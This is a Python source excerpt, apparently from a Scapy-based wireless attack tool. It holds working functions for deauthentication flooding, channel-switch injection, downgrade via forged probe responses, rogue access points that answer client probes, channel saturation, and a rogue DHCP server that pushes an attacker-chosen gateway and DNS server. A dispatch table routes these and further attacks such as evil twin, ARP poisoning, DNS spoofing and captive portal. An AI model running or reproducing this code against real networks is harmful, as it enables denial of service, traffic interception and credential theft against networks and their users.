        sendp(bc_pkt, iface=iface, count=count, inter=0.05, verbose=False)
        output_fn(f"[+] Mass deauth complete.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_channel_switch_injection(attack_id: str, target_bssid: str,
                                  target_channel: int, count: int,
                                  iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        output_fn(f"[*] Injecting CSA frames: {target_bssid} → channel {target_channel}")
        # CSA IE: ID=37, len=3, mode=1, new_ch, count=1
        csa_ie = Dot11Elt(ID=37, info=bytes([1, target_channel, 1]))
        dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                      addr2=target_bssid, addr3=target_bssid)
        beacon = Dot11Beacon(cap=0x2104)
        pkt = RadioTap() / dot11 / beacon / csa_ie
        sendp(pkt, iface=iface, count=count, inter=0.1, verbose=False)
        output_fn(f"[+] Injected {count} CSA frames. Clients may migrate to channel {target_channel}.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_downgrade(attack_id: str, target_ssid: str, target_protocol: str,
                   count: int, iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        output_fn(f"[*] Sending forged probe responses for '{target_ssid}' with {target_protocol} RSN IE...")
        # Build minimal RSN IE for target protocol
        if target_protocol == "OPEN":
            rsn_ie = b""
            cap = 0x0100
        elif target_protocol == "WPA":
            rsn_ie = b""  # No RSN IE, use WPA vendor IE
            cap = 0x0110
        else:  # WPA2
            # RSN IE with CCMP, PSK AKM
            rsn_ie = b"\x30\x14\x01\x00\x00\x0f\xac\x04\x01\x00\x00\x0f\xac\x04\x01\x00\x00\x0f\xac\x02"
            cap = 0x0411

        fake_mac = str(RandMAC())
        stop_ev = _attack_stop_events.get(attack_id)
        for i in range(count):
            if stop_ev and stop_ev.is_set():
                break
            dot11 = Dot11(type=0, subtype=5,
                          addr1="ff:ff:ff:ff:ff:ff", addr2=fake_mac, addr3=fake_mac)
            probe_resp = Dot11ProbeResp(cap=cap)
            pkt = (RadioTap() / dot11 / probe_resp /
                   Dot11Elt(ID="SSID", info=target_ssid) /
                   Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96"))
            if rsn_ie:
                pkt = pkt / Dot11Elt(ID=48, info=rsn_ie[2:])
            sendp(pkt, iface=iface, verbose=False)
            time.sleep(0.1)
        output_fn(f"[+] Sent {count} downgrade probe responses. Check if clients accept weaker auth.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_auth_bypass(attack_id: str, target_bssid: str, attempts: int,
                     iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        output_fn(f"[*] Sending crafted auth frames to {target_bssid}...")
        stop_ev = _attack_stop_events.get(attack_id)
        for i in range(attempts):
            if stop_ev and stop_ev.is_set():
                break
            our_mac = str(RandMAC())
            # Algo 0 = Open System, 2 = Shared Key
            for algo in [0, 1, 2]:
                pkt = (RadioTap() /
                       Dot11(addr1=target_bssid, addr2=our_mac, addr3=target_bssid) /
                       Dot11Auth(algo=algo, seqnum=1, status=0))
                sendp(pkt, iface=iface, verbose=False)
            output_fn(f"[*] Attempt {i+1}/{attempts}: tested auth algorithms 0,1,2 with {our_mac}")
            time.sleep(0.2)
        output_fn(f"[+] Auth bypass probe complete.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_ssid_probe_replay(attack_id: str, duration: int, iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        from capture.parser import _get_ssid
        output_fn(f"[*] Listening for probe requests to replay for {duration}s...")
        stop_ev = _attack_stop_events.get(attack_id)
        replayed = [0]

        def handle(pkt):
            if pkt.haslayer(Dot11ProbeReq):
                ssid = _get_ssid(pkt)
                if ssid:
                    src = (pkt[Dot11].addr2 or "").lower()
                    fake_ap = str(RandMAC())
                    resp = (RadioTap() /
                            Dot11(type=0, subtype=5,
                                  addr1=src, addr2=fake_ap, addr3=fake_ap) /
                            Dot11ProbeResp(cap=0x2104) /
                            Dot11Elt(ID="SSID", info=ssid) /
                            Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x24\x30\x48\x6c"))
                    sendp(resp, iface=iface, verbose=False)
                    replayed[0] += 1
                    output_fn(f"[!] Replied to {src} probing for '{ssid}'")

        sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
        sniffer.start()
        start_t = time.time()
        while time.time() - start_t < duration:
            if stop_ev and stop_ev.is_set():
                break
            time.sleep(0.5)
        sniffer.stop()
        output_fn(f"[+] Probe replay complete. {replayed[0]} responses sent.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_channel_interference(attack_id: str, channel: int, duration: int,
                              iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        from capture.channel_hopper import set_channel
        output_fn(f"[*] Setting {iface} to channel {channel}...")
        set_channel(iface, channel)
        output_fn(f"[*] Flooding channel {channel} for {duration}s...")
        stop_ev = _attack_stop_events.get(attack_id)
        start_t = time.time()
        count = 0
        while time.time() - start_t < duration:
            if stop_ev and stop_ev.is_set():
                break
            pkt = (RadioTap() /
                   Dot11(type=0, subtype=4,
                         addr1="ff:ff:ff:ff:ff:ff",
                         addr2=str(RandMAC()),
                         addr3="ff:ff:ff:ff:ff:ff") /
                   Dot11ProbeReq() /
                   Dot11Elt(ID="SSID", info="") /
                   Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x24\x30\x48\x6c"))
            sendp(pkt, iface=iface, verbose=False)
            count += 1
        output_fn(f"[+] Channel saturation complete. {count} frames sent on channel {channel}.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_rogue_dhcp(attack_id: str, interface: str, gateway_ip: str,
                    dns_ip: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import BOOTP, DHCP, get_if_addr, get_if_hwaddr
        output_fn(f"[*] Starting rogue DHCP server on {interface}...")
        output_fn(f"[*] Advertising gateway: {gateway_ip} | DNS: {dns_ip}")
        stop_ev = _attack_stop_events.get(attack_id)
        offered = [0]

        def handle(pkt):
            if pkt.haslayer(DHCP):
                dhcp_type = [x[1] for x in pkt[DHCP].options if isinstance(x, tuple) and x[0] == 'message-type']
                if dhcp_type and dhcp_type[0] in (1, 3):  # DISCOVER or REQUEST
                    try:
                        hw_addr = pkt[Ether].src
                        our_mac = get_if_hwaddr(interface)
                        offer_ip = f"192.168.200.{10 + offered[0]}"
                        offer = (Ether(dst="ff:ff:ff:ff:ff:ff", src=our_mac) /
                                 IP(src=gateway_ip, dst="255.255.255.255") /
                                 UDP(sport=67, dport=68) /
                                 BOOTP(op=2, yiaddr=offer_ip, siaddr=gateway_ip,
                                       chaddr=bytes.fromhex(hw_addr.replace(':', ''))) /
                                 DHCP(options=[("message-type", "offer"),
                                               ("server_id", gateway_ip),
                                               ("lease_time", 3600),
                                               ("subnet_mask", "255.255.255.0"),
                                               ("router", gateway_ip),
                                               ("name_server", dns_ip),
                                               "end"]))
                        sendp(offer, iface=interface, verbose=False)
                        offered[0] += 1
                        output_fn(f"[!] DHCP OFFER sent to {hw_addr}: IP={offer_ip} GW={gateway_ip}")
                    except Exception:
                        pass

        sniffer = AsyncSniffer(
            iface=interface,
            filter="udp and (port 67 or port 68)",
            prn=handle,
            store=False
        )
        sniffer.start()
        while not (stop_ev and stop_ev.is_set()):
            time.sleep(1.0)
        sniffer.stop()
        output_fn(f"[+] Rogue DHCP stopped. {offered[0]} leases offered.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


# ── Dispatch table ─────────────────────────────────────────────────────────────

def _run_attack(attack_id: str, attack_def: dict, target_bssid: str | None,
                target_mac: str | None, parameters: dict, socketio):
    result = _attack_states[attack_id]
    stop_ev = threading.Event()
    _attack_stop_events[attack_id] = stop_ev

    iface = _get_active_iface() or "wlan0"
    p = parameters or {}

    def output_fn(line: str):
        result["output"].append(line)
        if socketio:
            socketio.emit("attack_output", {"attackId": attack_id, "line": line, "status": "running"})

    output_fn(f"[*] {attack_def['name']} started")
    output_fn(f"[*] Interface: {iface}")
    if target_bssid:
        output_fn(f"[*] Target BSSID: {target_bssid}")
    if target_mac:
        output_fn(f"[*] Target Client: {target_mac}")

    try:
        aid = attack_id

        if aid == "deauth_flood":
            status = _run_deauth_flood(
                aid,
                target_bssid or p.get("target_bssid", ""),
                target_mac or p.get("target_client", "ff:ff:ff:ff:ff:ff"),
                int(p.get("count", 100)),
                int(p.get("interval", 50)),
                iface, output_fn
            )
        elif aid == "mass_deauth":
            status = _run_mass_deauth(
                aid, target_bssid or p.get("target_bssid", ""),
                int(p.get("count", 50)), iface, output_fn
            )
        elif aid == "evil_twin":
            status = _run_evil_twin(
                aid, p.get("ssid", "TestSSID"),
                int(p.get("channel", 6)),
                int(p.get("duration", 30)), iface, output_fn
            )
        elif aid == "beacon_flood":
            status = _run_beacon_flood(
                aid, int(p.get("count", 500)),
                p.get("ssid_prefix", "TestNet"), iface, output_fn
            )
        elif aid == "probe_harvester":
            status = _run_probe_harvester(
                aid, int(p.get("duration", 30)), iface, output_fn
            )
        elif aid == "handshake_capture":
            status = _run_handshake_capture(
                aid, target_bssid or p.get("target_bssid", ""),
                target_mac or p.get("target_client"),
                int(p.get("timeout", 60)), iface, output_fn
            )
        elif aid == "wps_audit":
            status = _run_wps_audit(
                aid, target_bssid or p.get("target_bssid"), output_fn
            )
        elif aid == "pmkid_attack":
            status = _run_pmkid(
                aid, target_bssid or p.get("target_bssid", ""),
                int(p.get("timeout", 30)), iface, output_fn
            )
        elif aid == "hidden_ssid_reveal":
            status = _run_hidden_ssid_reveal(
                aid, target_bssid or p.get("target_bssid", ""),
                int(p.get("duration", 15)), iface, output_fn
            )
        elif aid == "channel_switch_injection":
            status = _run_channel_switch_injection(
                aid, target_bssid or p.get("target_bssid", ""),
                int(p.get("target_channel", 1)),
                int(p.get("count", 10)), iface, output_fn
            )
        elif aid == "downgrade_attack":
            status = _run_downgrade(
                aid, p.get("target_ssid", ""),
                p.get("target_protocol", "WPA2"),
                int(p.get("count", 50)), iface, output_fn
            )
        elif aid == "arp_poison":
            status = _run_arp_poison(
                aid, p.get("interface", "eth0"),
                p.get("gateway_ip", "192.168.1.1"),
                p.get("target_ip", ""),
                int(p.get("duration", 30)), output_fn
            )
        elif aid == "dns_spoof":
            status = _run_dns_spoof(
                aid, p.get("interface", "eth0"),
                p.get("domain", "example.com"),
                p.get("redirect_ip", ""),
                int(p.get("duration", 30)), output_fn
            )
        elif aid == "ssid_probe_replay":
            status = _run_ssid_probe_replay(
                aid, int(p.get("duration", 20)), iface, output_fn
            )
        elif aid == "captive_portal":
            status = _run_captive_portal(
                aid, p.get("interface", "wlan0"),
                int(p.get("port", 8080)),
                p.get("template", "generic"), output_fn
            )
        elif aid == "rogue_dhcp":
            status = _run_rogue_dhcp(
                aid, p.get("interface", "eth0"),
                p.get("gateway_ip", "192.168.1.1"),
                p.get("dns_ip", "8.8.8.8"), output_fn
            )
        elif aid == "auth_bypass":
            status = _run_auth_bypass(
                aid, target_bssid or p.get("target_bssid", ""),
                int(p.get("attempts", 10)), iface, output_fn
            )
        elif aid == "channel_interference":
            status = _run_channel_interference(
                aid, int(p.get("channel", 6)),
                int(p.get("duration", 10)), iface, output_fn
            )
        else:
            output_fn(f"[!] Unknown attack: {aid}")
            status = "error"

    except Exception as e:
        output_fn(f"[!] Unhandled error: {e}")
        status = "error"

    result["status"] = status
    result["stoppedAt"] = _now_iso()
    result["result"] = f"Attack {status}."
    for a in ATTACK_REGISTRY:
        if a["id"] == attack_id:
            a["status"] = "idle"
    if socketio:
        socketio.emit("attack_complete", {"attackId": attack_id, "status": status})


def launch_attack(attack_id: str, target_bssid: str | None,
                  target_mac: str | None, parameters: dict, socketio) -> dict | None:
    attack_def = next((a for a in ATTACK_REGISTRY if a["id"] == attack_id), None)
    if not attack_def:
        return None

    result = {
        "attackId": attack_id,
        "name": attack_def["name"],
        "status": "running",
        "startedAt": _now_iso(),
        "stoppedAt": None,
        "targetBssid": target_bssid,
        "targetMac": target_mac,
        "output": [],
        "result": None,
    }
    _attack_states[attack_id] = result
    attack_def["status"] = "running"

    t = threading.Thread(
        target=_run_attack,
        args=(attack_id, attack_def, target_bssid, target_mac, parameters, socketio),
        daemon=True,
    )
    _attack_threads[attack_id] = t
    t.start()
    return result


def stop_attack(attack_id: str) -> dict | None:
    stop_ev = _attack_stop_events.get(attack_id)
    if stop_ev:
        stop_ev.set()

    result = _attack_states.get(attack_id)
    if not result:
        return None
    result["status"] = "completed"
    result["stoppedAt"] = _now_iso()
    result["output"].append("[*] Attack stopped by user.")
    for a in ATTACK_REGISTRY:
        if a["id"] == attack_id:
            a["status"] = "idle"
    return result
